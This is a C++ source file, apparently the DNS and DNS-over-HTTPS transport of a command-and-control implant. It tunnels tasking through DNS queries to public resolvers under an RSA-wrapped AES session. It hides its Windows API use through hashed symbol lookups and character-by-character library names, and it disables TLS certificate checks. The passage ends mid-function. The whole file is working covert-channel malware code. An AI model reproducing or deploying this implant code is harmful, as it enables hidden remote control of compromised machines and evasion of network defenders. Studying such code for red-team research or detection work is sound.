#include "ConnectorOpenMalleableDNS.h"
#include "DnsCodec.h"
#include "utils.h"
#include "ApiLoader.h"
#include "ProcLoader.h"
#include "Agent.h"
#include "../third_party/TinyRSA/TinyRSA.h"
extern "C" {
#include "../third_party/tiny-AES-c/aes.h"
}
extern "C" {
#include "../third_party/tiny-AES-c/aes.c"
}

extern Agent* g_Agent;

static inline void WriteBE32(BYTE* dst, ULONG val) {
    dst[0] = (BYTE)(val >> 24);
    dst[1] = (BYTE)(val >> 16);
    dst[2] = (BYTE)(val >> 8);
    dst[3] = (BYTE)(val);
}

static inline ULONG ReadBE32(const BYTE* src) {
    return ((ULONG)src[0] << 24) | ((ULONG)src[1] << 16) | ((ULONG)src[2] << 8) | (ULONG)src[3];
}

static inline ULONG ReadLE32(const BYTE* src) {
    return (ULONG)src[0] | ((ULONG)src[1] << 8) | ((ULONG)src[2] << 16) | ((ULONG)src[3] << 24);
}

static inline BOOL LooksLikeTaskBuffer(BYTE* data, ULONG size) {
    if (!data || size < 4)
        return FALSE;
    ULONG taskSize = ReadLE32(data);
    return taskSize <= size - 4 && taskSize + 4 == size;
}

static ULONG DnsNow(DNSFUNC* functions)
{
    if (functions && functions->GetTickCount)
        return functions->GetTickCount();
    return GenerateRandom32();
}

static void DnsDelay(DNSFUNC* functions, ULONG ms)
{
    if (functions && functions->Sleep)
        functions->Sleep(ms);
    else
        mySleep(ms);
}

static void CopyFirstDnsName(CHAR* dst, ULONG dstSize, const CHAR* src)
{
    if (!dst || !dstSize)
        return;

    dst[0] = 0;
    if (!src)
        return;

    while (*src == ' ' || *src == '\t' || *src == '\r' || *src == '\n')
        ++src;

    ULONG written = 0;
    while (*src && *src != ',' && *src != ';' && *src != ' ' && *src != '\t' && *src != '\r' && *src != '\n' && written + 1 < dstSize) {
        CHAR ch = *src++;
        if (ch >= 'A' && ch <= 'Z')
            ch = (CHAR)(ch - 'A' + 'a');
        dst[written++] = ch;
    }

    while (written > 0 && dst[written - 1] == '.')
        --written;
    dst[written] = 0;
}

static void FillRandomBytes(BYTE* buffer, ULONG size)
{
    for (ULONG i = 0; i < size; i++)
        buffer[i] = (BYTE)(GenerateRandom32() & 0xff);
}

static const CHAR* DNSRotationModeName(ULONG mode)
{
    if (mode == ROTATION_MODE_FALLBACK)
        return "fallback";
    if (mode == ROTATION_MODE_RANDOM)
        return "random";
    return "round_robin";
}

static BOOL Pkcs7Pad(BYTE* data, ULONG dataSize, BYTE** out, ULONG* outSize)
{
    ULONG pad = AES_BLOCKLEN - (dataSize % AES_BLOCKLEN);
    *outSize = dataSize + pad;
    *out = (BYTE*)MemAllocLocal(*outSize);
    if (!*out)
        return FALSE;
    if (data && dataSize)
        memcpy(*out, data, dataSize);
    for (ULONG i = dataSize; i < *outSize; i++)
        (*out)[i] = (BYTE)pad;
    return TRUE;
}

static BOOL Pkcs7Unpad(BYTE* data, ULONG dataSize, ULONG* outSize)
{
    if (!data || dataSize == 0 || (dataSize % AES_BLOCKLEN) != 0)
        return FALSE;
    BYTE pad = data[dataSize - 1];
    if (pad == 0 || pad > AES_BLOCKLEN || pad > dataSize)
        return FALSE;
    for (ULONG i = dataSize - pad; i < dataSize; i++) {
        if (data[i] != pad)
            return FALSE;
    }
    *outSize = dataSize - pad;
    return TRUE;
}

static BOOL BuildSessionEnvelope(BYTE* plain, ULONG plainSize, BYTE* aesKey, CHAR* rsaN, CHAR* rsaE, BYTE** out, ULONG* outSize)
{
    if (!aesKey || !rsaN || !rsaE || !out || !outSize)
        return FALSE;

    BYTE iv[AES_BLOCKLEN] = {0};
    FillRandomBytes(iv, sizeof(iv));

    BYTE* padded = NULL;
    ULONG paddedSize = 0;
    if (!Pkcs7Pad(plain, plainSize, &padded, &paddedSize))
        return FALSE;

    struct AES_ctx aes;
    AES_init_ctx_iv(&aes, aesKey, iv);
    AES_CBC_encrypt_buffer(&aes, padded, paddedSize);

    TinyRSA rsa;
    BYTE rsaBlock[512] = {0};
    if (!rsa.encrypt_bytes(aesKey, 16, rsaE, rsaN, rsaBlock, sizeof(rsaBlock))) {
        MemFreeLocal((LPVOID*)&padded, paddedSize);
        return FALSE;
    }

    *outSize = 5 + AES_BLOCKLEN + sizeof(rsaBlock) + paddedSize;
    *out = (BYTE*)MemAllocLocal(*outSize);
    if (!*out) {
        MemFreeLocal((LPVOID*)&padded, paddedSize);
        return FALSE;
    }

    ULONG offset = 0;
    (*out)[offset++] = 'O';
    (*out)[offset++] = 'M';
    (*out)[offset++] = 1;
    (*out)[offset++] = (BYTE)((sizeof(rsaBlock) >> 8) & 0xff);
    (*out)[offset++] = (BYTE)(sizeof(rsaBlock) & 0xff);
    memcpy(*out + offset, iv, AES_BLOCKLEN);
    offset += AES_BLOCKLEN;
    memcpy(*out + offset, rsaBlock, sizeof(rsaBlock));
    offset += sizeof(rsaBlock);
    memcpy(*out + offset, padded, paddedSize);

    memset(iv, 0, sizeof(iv));
    memset(rsaBlock, 0, sizeof(rsaBlock));
    MemFreeLocal((LPVOID*)&padded, paddedSize);
    return TRUE;
}

static BOOL EncryptSessionData(BYTE* plain, ULONG plainSize, BYTE* aesKey, BYTE** out, ULONG* outSize)
{
    if (!aesKey || !out || !outSize)
        return FALSE;

    BYTE iv[AES_BLOCKLEN] = {0};
    FillRandomBytes(iv, sizeof(iv));

    BYTE* padded = NULL;
    ULONG paddedSize = 0;
    if (!Pkcs7Pad(plain, plainSize, &padded, &paddedSize))
        return FALSE;

    struct AES_ctx aes;
    AES_init_ctx_iv(&aes, aesKey, iv);
    AES_CBC_encrypt_buffer(&aes, padded, paddedSize);

    *outSize = AES_BLOCKLEN + paddedSize;
    *out = (BYTE*)MemAllocLocal(*outSize);
    if (!*out) {
        MemFreeLocal((LPVOID*)&padded, paddedSize);
        return FALSE;
    }
    memcpy(*out, iv, AES_BLOCKLEN);
    memcpy(*out + AES_BLOCKLEN, padded, paddedSize);
    memset(iv, 0, sizeof(iv));
    MemFreeLocal((LPVOID*)&padded, paddedSize);
    return TRUE;
}

static BOOL DecryptSessionData(BYTE* data, ULONG dataSize, BYTE* aesKey, BYTE** out, ULONG* outSize)
{
    if (!data || !aesKey || dataSize < AES_BLOCKLEN * 2 || ((dataSize - AES_BLOCKLEN) % AES_BLOCKLEN) != 0)
        return FALSE;

    ULONG cipherSize = dataSize - AES_BLOCKLEN;
    BYTE* plain = (BYTE*)MemAllocLocal(cipherSize);
    if (!plain)
        return FALSE;
    memcpy(plain, data + AES_BLOCKLEN, cipherSize);

    struct AES_ctx aes;
    AES_init_ctx_iv(&aes, aesKey, data);
    AES_CBC_decrypt_buffer(&aes, plain, cipherSize);

    ULONG plainSize = 0;
    if (!Pkcs7Unpad(plain, cipherSize, &plainSize)) {
        MemFreeLocal((LPVOID*)&plain, cipherSize);
        return FALSE;
    }
    *out = plain;
    *outSize = plainSize;
    return TRUE;
}

static USHORT ParseQtypeCode(const CHAR* qtypeStr) {
    if (!qtypeStr || !qtypeStr[0])
        return 16; // TXT default
    CHAR qt[8];
    memset(qt, 0, sizeof(qt));
    int qi = 0;
    while (qtypeStr[qi] && qi < (int)sizeof(qt) - 1) {
        CHAR c = qtypeStr[qi];
        if (c >= 'a' && c <= 'z')
            c = (CHAR)(c - 'a' + 'A');
        qt[qi++] = c;
    }
    qt[qi] = '\0';
    if (qt[0] == 'A' && qt[1] == '\0')
        return 1;
    if (qt[0] == 'A' && qt[1] == 'A' && qt[2] == 'A' && qt[3] == 'A' && qt[4] == '\0')
        return 28;
    return 16;
}

void* ConnectorOpenMalleableDNS::operator new(size_t sz)
{
    void* p = MemAllocLocal(sz);
    return p;
}

void ConnectorOpenMalleableDNS::operator delete(void* p) noexcept
{
    MemFreeLocal(&p, sizeof(ConnectorOpenMalleableDNS));
}

ConnectorOpenMalleableDNS::ConnectorOpenMalleableDNS()
{
    this->functions = (DNSFUNC*)ApiWin->LocalAlloc(LPTR, sizeof(DNSFUNC));
    if (!this->functions)
        return;

    this->functions->LocalAlloc    = ApiWin->LocalAlloc;
    this->functions->LocalReAlloc  = ApiWin->LocalReAlloc;
    this->functions->LocalFree     = ApiWin->LocalFree;
    this->functions->WSAStartup    = ApiWin->WSAStartup;
    this->functions->WSACleanup    = ApiWin->WSACleanup;
    this->functions->socket        = ApiWin->socket;
    this->functions->closesocket   = ApiWin->closesocket;
    this->functions->sendto        = ApiWin->sendto;
    this->functions->recvfrom      = ApiWin->recvfrom;
    this->functions->select        = ApiWin->select;
    this->functions->gethostbyname = ApiWin->gethostbyname;
    this->functions->Sleep         = ApiWin->Sleep;
    this->functions->GetTickCount  = ApiWin->GetTickCount;
    this->functions->LoadLibraryA  = ApiWin->LoadLibraryA;
    this->functions->GetLastError  = ApiWin->GetLastError;

    // Initialize DoH functions structure
    this->dohFunctions = (DOHFUNC*)ApiWin->LocalAlloc(LPTR, sizeof(DOHFUNC));
}

ConnectorOpenMalleableDNS::~ConnectorOpenMalleableDNS()
{
    CloseConnector();
    if (this->dohFunctions) {
        if (this->functions && this->functions->LocalFree)
            this->functions->LocalFree(this->dohFunctions);
        this->dohFunctions = NULL;
    }
    if (this->functions) {
        if (this->functions->LocalFree)
            this->functions->LocalFree(this->functions);
        this->functions = NULL;
    }
}

// WSA initialization (called once)
BOOL ConnectorOpenMalleableDNS::InitWSA()
{
    if (this->wsaInitialized)
        return TRUE;

    if (!this->functions || !this->functions->WSAStartup)
        return FALSE;

    WSADATA wsaData;
    if (this->functions->WSAStartup(MAKEWORD(2, 2), &wsaData) != 0)
        return FALSE;

    this->wsaInitialized = TRUE;

    // Allocate reusable buffers
    if (!this->queryBuffer)
        this->queryBuffer = (BYTE*)MemAllocLocal(kQueryBufferSize);
    if (!this->respBuffer)
        this->respBuffer = (BYTE*)MemAllocLocal(kRespBufferSize);

    return TRUE;
}

// WSA cleanup (called on close)
void ConnectorOpenMalleableDNS::CleanupWSA()
{
    if (this->cachedSocket != INVALID_SOCKET) {
        if (this->functions && this->functions->closesocket)
            this->functions->closesocket(this->cachedSocket);
        this->cachedSocket = INVALID_SOCKET;
    }

    if (this->queryBuffer) {
        MemFreeLocal((LPVOID*)&this->queryBuffer, kQueryBufferSize);
        this->queryBuffer = NULL;
    }
    if (this->respBuffer) {
        MemFreeLocal((LPVOID*)&this->respBuffer, kRespBufferSize);
        this->respBuffer = NULL;
    }

    if (this->wsaInitialized && this->functions && this->functions->WSACleanup) {
        this->functions->WSACleanup();
        this->wsaInitialized = FALSE;
    }
}

BOOL ConnectorOpenMalleableDNS::InitDoH()
{
    if (this->dohInitialized)
        return TRUE;

    if (!this->functions || !this->functions->LoadLibraryA || !this->dohFunctions)
        return FALSE;

#if defined(API_RESOLUTION_GETPROCADDRESS)
    // Load wininet.dll
    CHAR wininet_c[12];
    wininet_c[0] = 'w';
    wininet_c[1] = 'i';
    wininet_c[2] = 'n';
    wininet_c[3] = 'i';
    wininet_c[4] = 'n';
    wininet_c[5] = 'e';
    wininet_c[6] = 't';
    wininet_c[7] = '.';
    wininet_c[8] = 'd';
    wininet_c[9] = 'l';
    wininet_c[10] = 'l';
    wininet_c[11] = 0;

    HMODULE hWininetModule = this->functions->LoadLibraryA(wininet_c);
    if (!hWininetModule || !ApiWin || !ApiWin->GetProcAddress)
        return FALSE;

    this->dohFunctions->InternetOpenA              = (decltype(InternetOpenA)*)              ApiWin->GetProcAddress(hWininetModule, "InternetOpenA");
    this->dohFunctions->InternetConnectA           = (decltype(InternetConnectA)*)           ApiWin->GetProcAddress(hWininetModule, "InternetConnectA");
    this->dohFunctions->HttpOpenRequestA           = (decltype(HttpOpenRequestA)*)           ApiWin->GetProcAddress(hWininetModule, "HttpOpenRequestA");
    this->dohFunctions->HttpSendRequestA           = (decltype(HttpSendRequestA)*)           ApiWin->GetProcAddress(hWininetModule, "HttpSendRequestA");
    this->dohFunctions->InternetSetOptionA         = (decltype(InternetSetOptionA)*)         ApiWin->GetProcAddress(hWininetModule, "InternetSetOptionA");
    this->dohFunctions->InternetQueryOptionA       = (decltype(InternetQueryOptionA)*)       ApiWin->GetProcAddress(hWininetModule, "InternetQueryOptionA");
    this->dohFunctions->HttpQueryInfoA             = (decltype(HttpQueryInfoA)*)             ApiWin->GetProcAddress(hWininetModule, "HttpQueryInfoA");
    this->dohFunctions->InternetQueryDataAvailable = (decltype(InternetQueryDataAvailable)*) ApiWin->GetProcAddress(hWininetModule, "InternetQueryDataAvailable");
    this->dohFunctions->InternetCloseHandle        = (decltype(InternetCloseHandle)*)        ApiWin->GetProcAddress(hWininetModule, "InternetCloseHandle");
    this->dohFunctions->InternetReadFile           = (decltype(InternetReadFile)*)           ApiWin->GetProcAddress(hWininetModule, "InternetReadFile");
#elif !defined(IAT_HIDING)
    this->dohFunctions->InternetOpenA              = InternetOpenA;
    this->dohFunctions->InternetConnectA           = InternetConnectA;
    this->dohFunctions->HttpOpenRequestA           = HttpOpenRequestA;
    this->dohFunctions->HttpSendRequestA           = HttpSendRequestA;
    this->dohFunctions->InternetSetOptionA         = InternetSetOptionA;
    this->dohFunctions->InternetQueryOptionA       = InternetQueryOptionA;
    this->dohFunctions->HttpQueryInfoA             = HttpQueryInfoA;
    this->dohFunctions->InternetQueryDataAvailable = InternetQueryDataAvailable;
    this->dohFunctions->InternetCloseHandle        = InternetCloseHandle;
    this->dohFunctions->InternetReadFile           = InternetReadFile;
#else
    // Load wininet.dll
    CHAR wininet_c[12];
    wininet_c[0] = 'w';
    wininet_c[1] = 'i';
    wininet_c[2] = 'n';
    wininet_c[3] = 'i';
    wininet_c[4] = 'n';
    wininet_c[5] = 'e';
    wininet_c[6] = 't';
    wininet_c[7] = '.';
    wininet_c[8] = 'd';
    wininet_c[9] = 'l';
    wininet_c[10] = 'l';
    wininet_c[11] = 0;

    HMODULE hWininetModule = this->functions->LoadLibraryA(wininet_c);
    if (!hWininetModule)
        return FALSE;

    this->dohFunctions->InternetOpenA              = (decltype(InternetOpenA)*)              GetSymbolAddress(hWininetModule, HASH_FUNC_INTERNETOPENA);
    this->dohFunctions->InternetConnectA           = (decltype(InternetConnectA)*)           GetSymbolAddress(hWininetModule, HASH_FUNC_INTERNETCONNECTA);
    this->dohFunctions->HttpOpenRequestA           = (decltype(HttpOpenRequestA)*)           GetSymbolAddress(hWininetModule, HASH_FUNC_HTTPOPENREQUESTA);
    this->dohFunctions->HttpSendRequestA           = (decltype(HttpSendRequestA)*)           GetSymbolAddress(hWininetModule, HASH_FUNC_HTTPSENDREQUESTA);
    this->dohFunctions->InternetSetOptionA         = (decltype(InternetSetOptionA)*)         GetSymbolAddress(hWininetModule, HASH_FUNC_INTERNETSETOPTIONA);
    this->dohFunctions->InternetQueryOptionA       = (decltype(InternetQueryOptionA)*)       GetSymbolAddress(hWininetModule, HASH_FUNC_INTERNETQUERYOPTIONA);
    this->dohFunctions->HttpQueryInfoA             = (decltype(HttpQueryInfoA)*)             GetSymbolAddress(hWininetModule, HASH_FUNC_HTTPQUERYINFOA);
    this->dohFunctions->InternetQueryDataAvailable = (decltype(InternetQueryDataAvailable)*) GetSymbolAddress(hWininetModule, HASH_FUNC_INTERNETQUERYDATAAVAILABLE);
    this->dohFunctions->InternetCloseHandle        = (decltype(InternetCloseHandle)*)        GetSymbolAddress(hWininetModule, HASH_FUNC_INTERNETCLOSEHANDLE);
    this->dohFunctions->InternetReadFile           = (decltype(InternetReadFile)*)           GetSymbolAddress(hWininetModule, HASH_FUNC_INTERNETREADFILE);
#endif

    if (!this->dohFunctions->InternetOpenA || !this->dohFunctions->HttpSendRequestA)
        return FALSE;

    CHAR* userAgent = (CHAR*)this->profile.user_agent;
    this->hInternet = this->dohFunctions->InternetOpenA(userAgent, INTERNET_OPEN_TYPE_PRECONFIG, NULL, NULL, 0);
    if (!this->hInternet)
        return FALSE;

    this->dohInitialized = TRUE;
    return TRUE;
}

void ConnectorOpenMalleableDNS::CleanupDoH()
{
    if (this->hInternet && this->dohFunctions && this->dohFunctions->InternetCloseHandle) {
        this->dohFunctions->InternetCloseHandle(this->hInternet);
        this->hInternet = NULL;
    }
    this->dohInitialized = FALSE;
}

void ConnectorOpenMalleableDNS::ParseDohResolvers(const CHAR* dohResolvers)
{
    this->dohResolverCount = 0;
    memset(this->dohResolverList, 0, sizeof(this->dohResolverList));
    for (ULONG i = 0; i < kMaxResolvers; ++i) {
        this->dohResolverFailCount[i] = 0;
        this->dohResolverDisabledUntil[i] = 0;
    }

    if (!dohResolvers || !dohResolvers[0])
        return;

    // Copy to temporary buffer for parsing
    CHAR tempBuf[1024];
    StrLCopyA(tempBuf, dohResolvers, sizeof(tempBuf));

    CHAR* p = tempBuf;
    while (*p && this->dohResolverCount < kMaxResolvers) {
        // Skip whitespace and separators
        while (*p == ' ' || *p == '\t' || *p == ',' || *p == ';' || *p == '\r' || *p == '\n') ++p;
        if (!*p) break;

        // Find end of URL
        CHAR* urlStart = p;
        while (*p && *p != ',' && *p != ';' && *p != ' ' && *p != '\t' && *p != '\r' && *p != '\n') ++p;
        CHAR savedChar = *p;
        if (*p) *p = '\0';

        // Parse URL: https://host/path or https://host:port/path
        DohResolverInfo* info = &this->dohResolverList[this->dohResolverCount];
        info->port = 443;  // Default HTTPS port

        CHAR* hostStart = urlStart;
        // Skip "https://" prefix if present
        if (hostStart[0] == 'h' && hostStart[1] == 't' && hostStart[2] == 't' && hostStart[3] == 'p') {
            hostStart += 4;
            if (*hostStart == 's') hostStart++;
            if (hostStart[0] == ':' && hostStart[1] == '/' && hostStart[2] == '/') {
                hostStart += 3;
            }
        }

        // Find path separator
        CHAR* pathStart = hostStart;
        while (*pathStart && *pathStart != '/' && *pathStart != ':') ++pathStart;

        // Check for port
        if (*pathStart == ':') {
            *pathStart = '\0';
            StrLCopyA(info->host, hostStart, sizeof(info->host));
            pathStart++;
            info->port = 0;
            while (*pathStart >= '0' && *pathStart <= '9') {
                info->port = info->port * 10 + (*pathStart - '0');
                pathStart++;
            }
            if (info->port == 0) 
                info->port = 443;
        }
        else {
            CHAR savedPath = *pathStart;
            *pathStart = '\0';
            StrLCopyA(info->host, hostStart, sizeof(info->host));
            *pathStart = savedPath;
        }

        // Copy path (default to /dns-query)
        if (*pathStart == '/')
            StrLCopyA(info->path, pathStart, sizeof(info->path));
        else
            StrLCopyA(info->path, "/dns-query", sizeof(info->path));

        if (info->host[0])
            this->dohResolverCount++;

        if (savedChar) {
            *p = savedChar;
            p++;
        }
    }
}

// Build DNS wire format query
BOOL ConnectorOpenMalleableDNS::BuildDnsWireQuery(const CHAR* qname, const CHAR* qtypeStr, BYTE* outBuf, ULONG outBufSize, ULONG* outLen)
{
    if (!outBuf || outBufSize < 512 || !outLen)
        return FALSE;

    *outLen = 0;
    memset(outBuf, 0, outBufSize);

    // DNS header
    USHORT id = (USHORT)(DnsNow(this->functions) & 0xFFFF);
    outBuf[0] = (BYTE)(id >> 8);
    outBuf[1] = (BYTE)(id & 0xFF);
    outBuf[2] = 0x01;  // RD flag
    outBuf[3] = 0x00;
    outBuf[4] = 0x00;
    outBuf[5] = 0x01;  // QDCOUNT = 1

    ULONG offset = 12;

    // Encode query name
    int nameLen = DnsCodec::EncodeName(qname, outBuf + offset, outBufSize - offset - 4);
    if (nameLen < 0)
        return FALSE;
    offset += nameLen;

    USHORT qtypeCode = ParseQtypeCode(qtypeStr);

    outBuf[offset++] = (BYTE)(qtypeCode >> 8);
    outBuf[offset++] = (BYTE)(qtypeCode & 0xFF);
    outBuf[offset++] = 0x00;
    outBuf[offset++] = 0x01;  // IN class

    *outLen = offset;
    return TRUE;
}

// Parse DNS wire format response (reuse logic from QuerySingle)
BOOL ConnectorOpenMalleableDNS::ParseDnsWireResponse(BYTE* response, ULONG respLen, const CHAR* qtypeStr, BYTE* outBuf, ULONG outBufSize, ULONG* outSize)
{
    *outSize = 0;
    if (!response || respLen <= 12 || !outBuf)
        return FALSE;

    USHORT qtypeCode = ParseQtypeCode(qtypeStr);

    // Parse DNS response
    int qdcount = (response[4] << 8) | response[5];
    int ancount = (response[6] << 8) | response[7];
    int pos = 12;

    // Skip questions
    for (int qi = 0; qi < qdcount; ++qi) {
        while (pos < (int)respLen && response[pos] != 0) {
            if ((response[pos] & 0xC0) == 0xC0) {
                pos += 2;
                break;
            }
            pos += response[pos] + 1;
        }
        pos++;
        pos += 4;
    }

    // Parse answers
    ULONG written = 0;
    for (int ai = 0; ai < ancount; ++ai) {
        if (pos + 12 > (int)respLen)
            return FALSE;
        if ((response[pos] & 0xC0) == 0xC0)
            pos += 2;
        else {
            while (pos < (int)respLen && response[pos] != 0) {
                pos += response[pos] + 1;
            }
            pos++;
        }
        USHORT type = (response[pos] << 8) | response[pos + 1];
        pos += 2;
        pos += 2; // class
        pos += 4; // TTL
        USHORT rdlen = (response[pos] << 8) | response[pos + 1];
        pos += 2;
        if (pos + rdlen > (int)respLen)
            return FALSE;

        if (qtypeCode == 16 && type == 16 && rdlen > 0) {
            // TXT record
            USHORT consumed = 0;
            ULONG txtWritten = 0;
            while (consumed < rdlen) {
                if (pos + consumed >= (int)respLen)
                    break;
                BYTE txtLen = response[pos + consumed];
                consumed++;
                if (consumed + txtLen > rdlen)
                    break;
                if (txtLen > 0 && txtWritten + txtLen <= outBufSize) {
                    memcpy(outBuf + txtWritten, response + pos + consumed, txtLen);
                    txtWritten += txtLen;
                }
                consumed += txtLen;
            }
            if (txtWritten > 0) {
                *outSize = txtWritten;
                return TRUE;
            }
        }
        else if (qtypeCode == 1 && type == 1 && rdlen >= 4) {
            // A record
            if (written + 4 <= outBufSize) {
                memcpy(outBuf + written, response + pos, 4);
                written += 4;
            }
        }
        else if (qtypeCode == 28 && type == 28 && rdlen >= 16) {
            // AAAA record
            if (written + 16 <= outBufSize) {
                memcpy(outBuf + written, response + pos, 16);
                written += 16;
            }
        }
        pos += rdlen;
    }

    if ((qtypeCode == 1 || qtypeCode == 28) && written > 0) {
        *outSize = written;
        return TRUE;
    }

    return FALSE;
}

// Single DoH query via HTTPS POST
BOOL ConnectorOpenMalleableDNS::QueryDoH(const CHAR* qname, const DohResolverInfo* resolver, const CHAR* qtypeStr, BYTE* outBuf, ULONG outBufSize, ULONG* outSize)
{
    *outSize = 0;
    if (!this->dohInitialized && !InitDoH())
        return FALSE;

    if (!resolver || !resolver->host[0] || !this->dohFunctions)
        return FALSE;

    // Build DNS wire format query
    BYTE dnsQuery[512];
    ULONG queryLen = 0;
    if (!BuildDnsWireQuery(qname, qtypeStr, dnsQuery, sizeof(dnsQuery), &queryLen))
        return FALSE;

    // Connect to DoH server
    HINTERNET hConnect = this->dohFunctions->InternetConnectA( this->hInternet, resolver->host, resolver->port, NULL, NULL, INTERNET_SERVICE_HTTP, 0, 0 );
    if (!hConnect)
        return FALSE;

    // Open POST request
    CHAR acceptTypes[] = "application/dns-message";
    LPCSTR rgpszAcceptTypes[] = { acceptTypes, NULL };
    DWORD flags = INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_KEEP_CONNECTION | INTERNET_FLAG_NO_UI | INTERNET_FLAG_NO_COOKIES | INTERNET_FLAG_SECURE;

    HINTERNET hRequest = this->dohFunctions->HttpOpenRequestA( hConnect, "POST", resolver->path, NULL, NULL, rgpszAcceptTypes, flags, 0 );
    if (!hRequest) {
        this->dohFunctions->InternetCloseHandle(hConnect);
        return FALSE;
    }

    // Set security flags to ignore certificate errors for DoH.
    DWORD dwFlags;
    DWORD dwBuffer = sizeof(DWORD);
    if (this->dohFunctions->InternetQueryOptionA(hRequest, INTERNET_OPTION_SECURITY_FLAGS, &dwFlags, &dwBuffer)) {
        dwFlags |= SECURITY_FLAG_IGNORE_UNKNOWN_CA | INTERNET_FLAG_IGNORE_CERT_CN_INVALID;
        this->dohFunctions->InternetSetOptionA(hRequest, INTERNET_OPTION_SECURITY_FLAGS, &dwFlags, sizeof(dwFlags));
    }

    // Set Content-Type header for DoH
    CHAR headers[] = "Content-Type: application/dns-message\r\nAccept: application/dns-message\r\n";

    // Send request with DNS query as body
    BOOL sendOk = this->dohFunctions->HttpSendRequestA( hRequest, headers, (DWORD)-1, (LPVOID)dnsQuery, queryLen );
    BOOL result = FALSE;
    if (sendOk) {
        // Check status code
        CHAR statusCode[32];
        DWORD statusCodeLen = sizeof(statusCode);
        if (this->dohFunctions->HttpQueryInfoA(hRequest, HTTP_QUERY_STATUS_CODE, statusCode, &statusCodeLen, 0)) {
            int status = 0;
            for (int i = 0; statusCode[i] >= '0' && statusCode[i] <= '9'; i++) {
                status = status * 10 + (statusCode[i] - '0');
            }

            if (status == 200) {
                // Read response
                BYTE respBuf[4096];
                DWORD totalRead = 0;
                DWORD bytesRead = 0;
                DWORD bytesAvailable = 0;

                while (this->dohFunctions->InternetQueryDataAvailable(hRequest, &bytesAvailable, 0, 0) && bytesAvailable > 0) {
                    if (totalRead + bytesAvailable > sizeof(respBuf))
                        bytesAvailable = sizeof(respBuf) - totalRead;
                    if (bytesAvailable == 0)
                        break;

                    if (this->dohFunctions->InternetReadFile(hRequest, respBuf + totalRead, bytesAvailable, &bytesRead)) {
                        totalRead += bytesRead;
                        if (bytesRead == 0)
                            break;
                    }
                    else {
                        break;
                    }
                }

                // Parse DNS response
                if (totalRead > 12) {
                    result = ParseDnsWireResponse(respBuf, totalRead, qtypeStr, outBuf, outBufSize, outSize);
                }
            }
        }
    }

    this->dohFunctions->InternetCloseHandle(hRequest);
    this->dohFunctions->InternetCloseHandle(hConnect);

    return result;
}

BOOL ConnectorOpenMalleableDNS::QueryDoHWithRotation(const CHAR* qname, const CHAR* qtypeStr, BYTE* outBuf, ULONG outBufSize, ULONG* outSize)
{
    if (!outSize)
        return FALSE;
    *outSize = 0;

    if (this->dohResolverCount == 0)
        return FALSE;

    for (ULONG i = 0; i < this->dohResolverCount; ++i) {
        ULONG idx = (this->currentDohResolverIndex + i) % this->dohResolverCount;
        DohResolverInfo* resolver = &this->dohResolverList[idx];
        if (!resolver->host[0]) continue;

        ULONG nowTick = DnsNow(this->functions);
        if (this->dohResolverDisabledUntil[idx] && nowTick < this->dohResolverDisabledUntil[idx])
            continue;

        if (QueryDoH(qname, resolver, qtypeStr, outBuf, outBufSize, outSize)) {
            this->currentDohResolverIndex = idx;
            this->dohResolverFailCount[idx] = 0;
            this->dohResolverDisabledUntil[idx] = 0;
            return TRUE;
        }

        this->dohResolverFailCount[idx]++;

        if (this->dohResolverFailCount[idx] >= kMaxFailCount) {
            ULONG backoff = 30000;
            if (this->sleepDelaySeconds > 0) {
                ULONG b = this->sleepDelaySeconds * 2000;
                if (b < 5000) b = 5000;
                if (b > 30000) b = 30000;
                backoff = b;
            }
            ULONG currentTick = DnsNow(this->functions);
            ULONG jitter = currentTick & 0x0FFF;
            this->dohResolverDisabledUntil[idx] = currentTick + backoff + jitter;
            this->dohResolverFailCount[idx] = 0;
        }
    }
    return FALSE;
}

// Get socket (reuse cached or create new)
SOCKET ConnectorOpenMalleableDNS::GetSocket()
{
    if (this->cachedSocket != INVALID_SOCKET)
        return this->cachedSocket;

    if (!this->functions || !this->functions->socket)
        return INVALID_SOCKET;

    this->cachedSocket = this->functions->socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    return this->cachedSocket;
}

// Release socket (keep cached unless forced close)
void ConnectorOpenMalleableDNS::ReleaseSocket(SOCKET s, BOOL forceClose)
{
    if (s == INVALID_SOCKET)
        return;

    if (forceClose) {
        if (this->functions && this->functions->closesocket)
            this->functions->closesocket(s);
        if (s == this->cachedSocket)
            this->cachedSocket = INVALID_SOCKET;
    }
    // If not forced, keep socket cached for reuse
}

// Private helper: Initialize DNS metadata header
void ConnectorOpenMalleableDNS::MetaV1Init(DNS_META_V1* h)
{
    if (!h)
        return;
    h->version = 1;
    h->metaFlags = 0;
    h->reserved = 0;
    h->downAckOffset = 0;
}

// Private helper: Build wire sequence number
ULONG ConnectorOpenMalleableDNS::BuildWireSeq(ULONG logicalSeq, ULONG signalBits)
{
    ULONG seqCounter = logicalSeq & 0x0FFF;
    ULONG sig = signalBits & 0x0F;
    return (sig << 12) | seqCounter;
}

// Private helper: Parse resolver list
void ConnectorOpenMalleableDNS::ParseResolvers(const CHAR* resolvers)
{
    this->resolverCount = 0;
    memset(this->rawResolvers, 0, sizeof(this->rawResolvers));
    for (ULONG i = 0; i < kMaxResolvers; ++i) {
        this->resolverList[i] = NULL;
        this->resolverFailCount[i] = 0;
        this->resolverDisabledUntil[i] = 0;
    }

    if (resolvers && resolvers[0])
        StrLCopyA(this->rawResolvers, resolvers, sizeof(this->rawResolvers));
    else
        StrLCopyA(this->rawResolvers, (CHAR*)"8.8.8.8,1.1.1.1,9.9.9.9", sizeof(this->rawResolvers));
    CHAR* p = this->rawResolvers;
    while (*p && this->resolverCount < kMaxResolvers) {
        while (*p == ' ' || *p == '\t' || *p == ',' || *p == ';' || *p == '\r' || *p == '\n') ++p;
        if (!*p) 
            break;
        this->resolverList[this->resolverCount++] = p;
        while (*p && *p != ',' && *p != ';' && *p != ' ' && *p != '\t' && *p != '\r' && *p != '\n') ++p;
        if (*p) *p++ = '\0';
    }
}

// Private helper: Build ACK data buffer
void ConnectorOpenMalleableDNS::BuildAckData(BYTE* ackData, ULONG ackOffset, ULONG nonce, ULONG taskNonce)
{
    WriteBE32(ackData, ackOffset);
    WriteBE32(ackData + 4, nonce);
    WriteBE32(ackData + 8, taskNonce);
}

// Private helper: Reset download state
void ConnectorOpenMalleableDNS::ResetDownload()
{
    if (this->downBuf && this->downTotal) {
        MemFreeLocal((LPVOID*)&this->downBuf, this->downTotal);
    }
    this->downBuf = NULL;
    this->downTotal = 0;
    this->downFilled = 0;
    this->downAckOffset = 0;
    this->downTaskNonce = 0;
    this->hasPendingTasks = FALSE;
